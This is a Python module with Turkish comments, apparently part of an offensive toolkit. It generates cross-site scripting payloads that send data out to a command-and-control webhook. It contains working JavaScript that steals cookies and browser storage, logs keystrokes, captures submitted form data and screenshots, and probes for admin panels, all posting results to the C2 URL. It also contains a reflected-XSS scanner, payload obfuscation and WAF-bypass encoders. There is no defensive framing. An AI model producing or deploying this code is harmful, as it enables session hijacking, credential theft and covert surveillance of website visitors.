"""
Advanced XSS Engine - XSS Payload Generation & Data Exfiltration Module

Bu modül, gelişmiş XSS payloadları oluşturur ve hedeften veri sızdırmak için
özelleştirilmiş JavaScript kodları üretir.
"""

import asyncio
import logging
import random
import base64
import urllib.parse
from typing import Dict, List, Optional, Any
from datetime import datetime

import aiohttp
from config import C2_WEBHOOK_URL, XSS_HANDLER_CONFIG, OBFUSCATE_PAYLOADS


class XSSEngine:
    """Gelişmiş XSS payload generation ve exfiltration motoru"""
    
    def __init__(self):
        self.logger = logging.getLogger(self.__class__.__name__)
        self.c2_url = C2_WEBHOOK_URL
        
    # ========================================================================
    # PAYLOAD GENERATİON
    # ========================================================================
    
    def generate_exfil_payload(
        self,
        target_data: List[str] = None,
        obfuscate: bool = True
    ) -> str:
        """
        Veri sızdırma payload'u oluştur
        
        Args:
            target_data: Hedef veri tipleri (cookies, localStorage vb.)
            obfuscate: Payload'u obfuscate et
            
        Returns:
            JavaScript payload kodu
        """
        if target_data is None:
            target_data = XSS_HANDLER_CONFIG["target_data"]
        
        # Temel exfiltration payload'u
        payload = self._build_exfiltration_script(target_data)
        
        # Obfuscation uygula
        if obfuscate and OBFUSCATE_PAYLOADS:
            payload = self._obfuscate_javascript(payload)
        
        return payload
    
    def _build_exfiltration_script(self, target_data: List[str]) -> str:
        """Veri çalma JavaScript kodunu oluştur"""
        
        script_parts = [
            "(function() {",
            "    var exfilData = {};",
        ]
        
        # Cookie çalma
        if "cookies" in target_data:
            script_parts.append("""
    exfilData.cookies = document.cookie;
            """)
        
        # localStorage çalma
        if "localStorage" in target_data:
            script_parts.append("""
    try {
        var localStorageData = {};
        for (var i = 0; i < localStorage.length; i++) {
            var key = localStorage.key(i);
            localStorageData[key] = localStorage.getItem(key);
        }
        exfilData.localStorage = localStorageData;
    } catch(e) { exfilData.localStorageError = e.message; }
            """)
        
        # sessionStorage çalma
        if "sessionStorage" in target_data:
            script_parts.append("""
    try {
        var sessionStorageData = {};
        for (var i = 0; i < sessionStorage.length; i++) {
            var key = sessionStorage.key(i);
            sessionStorageData[key] = sessionStorage.getItem(key);
        }
        exfilData.sessionStorage = sessionStorageData;
    } catch(e) { exfilData.sessionStorageError = e.message; }
            """)
        
        # DOM içeriği
        if "document.body.innerHTML" in target_data:
            script_parts.append("""
    exfilData.pageContent = document.body.innerHTML.substring(0, 5000); // İlk 5KB
            """)
        
        # Kullanıcı bilgileri
        script_parts.append("""
    exfilData.userAgent = navigator.userAgent;
    exfilData.url = window.location.href;
    exfilData.referrer = document.referrer;
    exfilData.timestamp = new Date().toISOString();
        """)
        
        # C2'ye gönder
        script_parts.append(f"""
    // Veriyi C2'ye gönder
    fetch('{self.c2_url}', {{
        method: 'POST',
        mode: 'no-cors',
        headers: {{
            'Content-Type': 'application/json',
        }},
        body: JSON.stringify(exfilData)
    }}).catch(function(err) {{
        // Hata durumunda alternatif exfiltration
        new Image().src = '{self.c2_url}?data=' + encodeURIComponent(btoa(JSON.stringify(exfilData)));
    }});
        """)
        
        script_parts.append("})();")
        
        return "\n".join(script_parts)
    
    def _obfuscate_javascript(self, code: str) -> str:
        """JavaScript kodunu obfuscate et"""
        
        # Basit obfuscation teknikleri
        
        # 1. String'leri hex'e çevir
        def hex_encode_strings(text):
            # String literalleri bul ve encode et
            import re
            pattern = r"'([^']+)'"
            
            def replace_func(match):
                original = match.group(1)
                # Özel karakterleri korumak için dikkatli ol
                if len(original) > 50 or original in ['POST', 'no-cors', 'application/json']:
                    return match.group(0)
                hex_str = ''.join([f'\\x{ord(c):02x}' for c in original])
                return f"'{hex_str}'"
            
            return re.sub(pattern, replace_func, text)
        
        # 2. Değişken isimlerini rastgele yap
        var_mapping = {
            'exfilData': self._random_var_name(),
            'localStorageData': self._random_var_name(),
            'sessionStorageData': self._random_var_name(),
        }
        
        obfuscated = code
        for old_var, new_var in var_mapping.items():
            obfuscated = obfuscated.replace(old_var, new_var)
        
        # 3. Whitespace'leri minimize et
        obfuscated = ' '.join(obfuscated.split())
        
        # 4. Bazı string'leri hex'e çevir (dikkatli)
        # obfuscated = hex_encode_strings(obfuscated)
        
        return obfuscated
    
    def _random_var_name(self) -> str:
        """Rastgele değişken ismi oluştur"""
        chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'
        return '_' + ''.join(random.choice(chars) for _ in range(8))
    
    # ========================================================================
    # ADVANCEDpayloadları
    # ========================================================================
    
    def generate_keylogger_payload(self) -> str:
        """Keylogger payload'u oluştur"""
        return f"""
(function() {{
    var keys = [];
    var sendInterval = 5000; // 5 saniyede bir gönder
    
    document.addEventListener('keypress', function(e) {{
        keys.push({{
            key: e.key,
            timestamp: Date.now(),
            url: window.location.href
        }});
    }});
    
    setInterval(function() {{
        if (keys.length > 0) {{
            fetch('{self.c2_url}', {{
                method: 'POST',
                mode: 'no-cors',
                body: JSON.stringify({{
                    type: 'keylog',
                    data: keys
                }})
            }});
            keys = [];
        }}
    }}, sendInterval);
}})();
        """
    
    def generate_form_stealer_payload(self) -> str:
        """Form verilerini çalan payload"""
        return f"""
(function() {{
    document.addEventListener('submit', function(e) {{
        var formData = {{}};
        var form = e.target;
        
        for (var i = 0; i < form.elements.length; i++) {{
            var element = form.elements[i];
            if (element.name) {{
                formData[element.name] = element.value;
            }}
        }}
        
        fetch('{self.c2_url}', {{
            method: 'POST',
            mode: 'no-cors',
            body: JSON.stringify({{
                type: 'form_steal',
                url: window.location.href,
                data: formData
            }})
        }});
    }}, true);
}})();
        """
    
    def generate_screenshot_payload(self) -> str:
        """Ekran görüntüsü çalan payload (html2canvas kullanarak)"""
        return f"""
(function() {{
    var script = document.createElement('script');
    script.src = 'https://html2canvas.hertzen.com/dist/html2canvas.min.js';
    script.onload = function() {{
        html2canvas(document.body).then(function(canvas) {{
            canvas.toBlob(function(blob) {{
                var formData = new FormData();
                formData.append('screenshot', blob, 'screenshot.png');
                formData.append('url', window.location.href);
                
                fetch('{self.c2_url}', {{
                    method: 'POST',
                    mode: 'no-cors',
                    body: formData
                }});
            }});
        }});
    }};
    document.head.appendChild(script);
}})();
        """
    
    def generate_session_hijack_payload(self) -> str:
        """Session hijacking payload - Admin paneline erişim denemesi"""
        return f"""
(function() {{
    var sessionData = {{
        cookies: document.cookie,
        sessionStorage: {{}},
        localStorage: {{}},
        url: window.location.href,
        timestamp: new Date().toISOString()
    }};
    
    // Storage'ları topla
    try {{
        for (var i = 0; i < sessionStorage.length; i++) {{
            var key = sessionStorage.key(i);
            sessionData.sessionStorage[key] = sessionStorage.getItem(key);
        }}
    }} catch(e) {{}}
    
    try {{
        for (var i = 0; i < localStorage.length; i++) {{
            var key = localStorage.key(i);
            sessionData.localStorage[key] = localStorage.getItem(key);
        }}
    }} catch(e) {{}}
    
    // C2'ye gönder
    fetch('{self.c2_url}/session', {{
        method: 'POST',
        mode: 'no-cors',
        headers: {{'Content-Type': 'application/json'}},
        body: JSON.stringify(sessionData)
    }});
    
    // Admin paneli tespiti
    var adminPaths = ['/admin', '/administrator', '/wp-admin', '/admin.php', '/dashboard'];
    adminPaths.forEach(function(path) {{
        fetch(path, {{method: 'HEAD', mode: 'no-cors'}})
            .then(function() {{
                fetch('{self.c2_url}/admin_found', {{
                    method: 'POST',
                    mode: 'no-cors',
                    body: JSON.stringify({{url: window.location.origin + path}})
                }});
            }})
            .catch(function() {{}});
    }});
}})();
        """
    
    # ========================================================================
    # XSS TESPİT VE TARAMA
    # ========================================================================
    
    async def scan_for_xss(
        self,
        target_url: str,
        parameters: Optional[List[str]] = None
    ) -> List[Dict[str, Any]]:
        """
        Hedef URL'de XSS zafiyeti tara
        
        Args:
            target_url: Hedef URL
            parameters: Test edilecek parametreler (yoksa otomatik tespit)
            
        Returns:
            Bulunan XSS zafiyetleri listesi
        """
        self.logger.info(f"🔍 XSS taraması başlatılıyor: {target_url}")
        
        vulnerabilities = []
        
        # Test payloadları
        test_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg/onload=alert('XSS')>",
            "'-alert('XSS')-'",
            '"><script>alert(String.fromCharCode(88,83,83))</script>',
        ]
        
        # Parametreleri tespit et (basit)
        if not parameters:
            parameters = await self._detect_parameters(target_url)
        
        # Her parametre için test et
        async with aiohttp.ClientSession() as session:
            for param in parameters:
                for payload in test_payloads:
                    vuln = await self._test_xss_payload(
                        session,
                        target_url,
                        param,
                        payload
                    )
                    
                    if vuln:
                        vulnerabilities.append(vuln)
                        self.logger.warning(f"🚨 XSS bulundu: {param}")
                        break  # İlk başarılı payload yeter
        
        return vulnerabilities
    
    async def _detect_parameters(self, url: str) -> List[str]:
        """URL'den parametreleri çıkar"""
        from urllib.parse import urlparse, parse_qs
        
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        return list(params.keys()) if params else ['q', 'search', 'id', 'page']
    
    async def _test_xss_payload(
        self,
        session: aiohttp.ClientSession,
        url: str,
        parameter: str,
        payload: str
    ) -> Optional[Dict[str, Any]]:
        """XSS payload'unu test et"""
        
        try:
            # URL'ye payload ekle
            if '?' in url:
                test_url = f"{url}&{parameter}={urllib.parse.quote(payload)}"
            else:
                test_url = f"{url}?{parameter}={urllib.parse.quote(payload)}"
            
            async with session.get(test_url, timeout=10, ssl=False) as response:
                content = await response.text()
                
                # Payload reflected mı?
                if payload in content or payload.replace('"', '&quot;') in content:
                    # Basit XSS tespiti (production'da daha karmaşık kontroller gerekir)
                    return {
                        "type": "XSS",
                        "url": url,
                        "parameter": parameter,
                        "payload": payload,
                        "severity": "HIGH",
                        "method": "GET",
                    }
        
        except Exception as e:
            self.logger.debug(f"XSS test hatası: {e}")
        
        return None
    
    # ========================================================================
    # ENCODING & BYPASS
    # ========================================================================
    
    def encode_payload(self, payload: str, encoding: str = "url") -> str:
        """Payload'u encode et (WAF bypass için)"""
        
        if encoding == "url":
            return urllib.parse.quote(payload)
        
        elif encoding == "double_url":
            return urllib.parse.quote(urllib.parse.quote(payload))
        
        elif encoding == "base64":
            encoded = base64.b64encode(payload.encode()).decode()
            return f"<script>eval(atob('{encoded}'))</script>"
        
        elif encoding == "hex":
            hex_payload = ''.join([f'\\x{ord(c):02x}' for c in payload])
            return f"<script>eval('{hex_payload}')</script>"
        
        elif encoding == "unicode":
            unicode_payload = ''.join([f'\\u{ord(c):04x}' for c in payload])
            return f"<script>eval('{unicode_payload}')</script>"
        
        return payload
    
    def generate_bypass_variations(self, payload: str) -> List[str]:
        """WAF bypass için payload varyasyonları oluştur"""
        
        variations = [
            payload,
            payload.upper(),
            payload.lower(),
            payload.replace('<', '%3C').replace('>', '%3E'),
            payload.replace(' ', '/**/'),
            payload.replace('script', 'ScRiPt'),
            f"/*{payload}*/",
            payload.replace('=', '=\n'),
        ]
        
        return variations
